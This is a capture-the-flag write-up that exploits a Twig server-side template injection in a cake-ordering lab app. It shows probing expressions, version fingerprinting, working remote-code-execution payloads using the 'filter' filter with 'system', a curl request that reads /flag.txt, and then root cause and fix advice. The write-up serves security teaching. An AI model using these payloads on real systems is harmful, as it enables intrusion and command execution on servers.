# BakeTake — Twig Server-Side Template Injection (SSTI)

**Platform:** WEBVERSE 2026  
**Category:** Web Exploitation  
**Vulnerability:** Twig Server-Side Template Injection (SSTI)  
**Difficulty:** —  
**Flag:** `WEBVERSE{d0a1998bf23e00db7c9aedd1d8ebfa61}`

---

## 1. Challenge Overview

BakeTake is a celebration cake ordering application where users can customize their cake by entering a personal message.

After submitting the order, the application generates a preview:

```text
Your cake will say: <your message>
```

The challenge hint suggested looking closely at how this preview was constructed.

My objective was to investigate whether user-controlled input was being processed as ordinary text or interpreted by a server-side template engine.

## 2. Identifying the Vulnerability

I started by testing HTML injection in the message field:

```html
<b>TESTBOLD</b>
```

The preview rendered the text as HTML without escaping it.

Next, I tested common Twig expressions:

```twig
{{7*7}}
```

**Result:** `49`

```twig
{{7+7}}
```

**Result:** `14`

I also tested string concatenation:

```twig
{{"a"~"b"}}
```

**Result:** `ab`

Twig statements were also executed:

```twig
{% set x=7*7 %}{{x}}
```

**Result:** `49`

These results confirmed that the application was evaluating user input as Twig template syntax.

## 3. Identifying the Template Engine

To understand the environment, I tested:

```twig
{{_self}}
```

The application returned:

```text
__string_template__202808f349e816a43a407ca5876ba9ef
```

I then checked the PHP version:

```twig
{{constant("PHP_VERSION")}}
```

**Result:** `8.2.36`

And the Twig version:

```twig
{{constant("Twig\\Environment::VERSION")}}
```

**Result:** `3.31.1`

This provided evidence that the application was using Twig 3.x.

The likely root cause was constructing a template string using user-controlled input, rather than passing the message as a template variable.

## 4. Achieving Remote Code Execution

My first attempt involved the older Twig technique:

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}
```

However, this approach did not work in the current Twig environment.

I then investigated Twig's higher-order filters.

The `filter` filter can accept a PHP callable name. This allowed me to test whether a PHP function could be invoked through template evaluation.

First, I tested command execution:

```twig
{{ ["id"]|filter("system") }}
```

**Result:**

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This confirmed successful command execution under the web server's account.

## 5. Retrieving the Flag

With command execution confirmed, I used the following payload:

```twig
{{ ["cat /flag.txt"]|filter("system") }}
```

I submitted it to the preview endpoint:

```bash
curl -X POST "https://952393f6-8469-baketake-c0880.mystery-challenges.webverselabs-pro.com/preview.php" \
  --data-urlencode 'message={{ ["cat /flag.txt"]|filter("system") }}' \
  --data-urlencode 'cake=Celebration Cake' \
  --data-urlencode 'size=6' \
  --data-urlencode 'flavor=Vanilla' \
  --data-urlencode 'occasion=Birthday'
```

The response contained the flag:

```text
WEBVERSE{d0a1998bf23e00db7c9aedd1d8ebfa61}
```

## 6. Root Cause

The application appears to concatenate user-controlled input directly into a Twig template string.

Conceptually, the vulnerable implementation resembles:

```php
$template = $twig->createTemplate(
    "Your cake will say: " . $message
);

echo $template->render();
```

As a result, Twig interprets expressions inside the message instead of treating them as plain user data.

## 7. Recommended Fix

Never construct template source code using untrusted input.

Instead, pass user input as a template variable:

```php
echo $twig->render('preview.twig', [
    'message' => $message
]);
```

Inside `preview.twig`:

```twig
Your cake will say: {{ message }}
```

Additional security measures:

- Enable Twig autoescaping.
- Use Twig Sandbox when user-controlled templates are required.
- Avoid exposing dangerous PHP functions to templates.
- Treat user input as data, never executable template source.

## 8. Key Takeaway

This challenge demonstrated how Server-Side Template Injection can escalate into Remote Code Execution when user input is compiled as template source.

The important lesson is simple: **Never concatenate untrusted input into a template string.**

---

**Flag:** `WEBVERSE{d0a1998bf23e00db7c9aedd1d8ebfa61}`
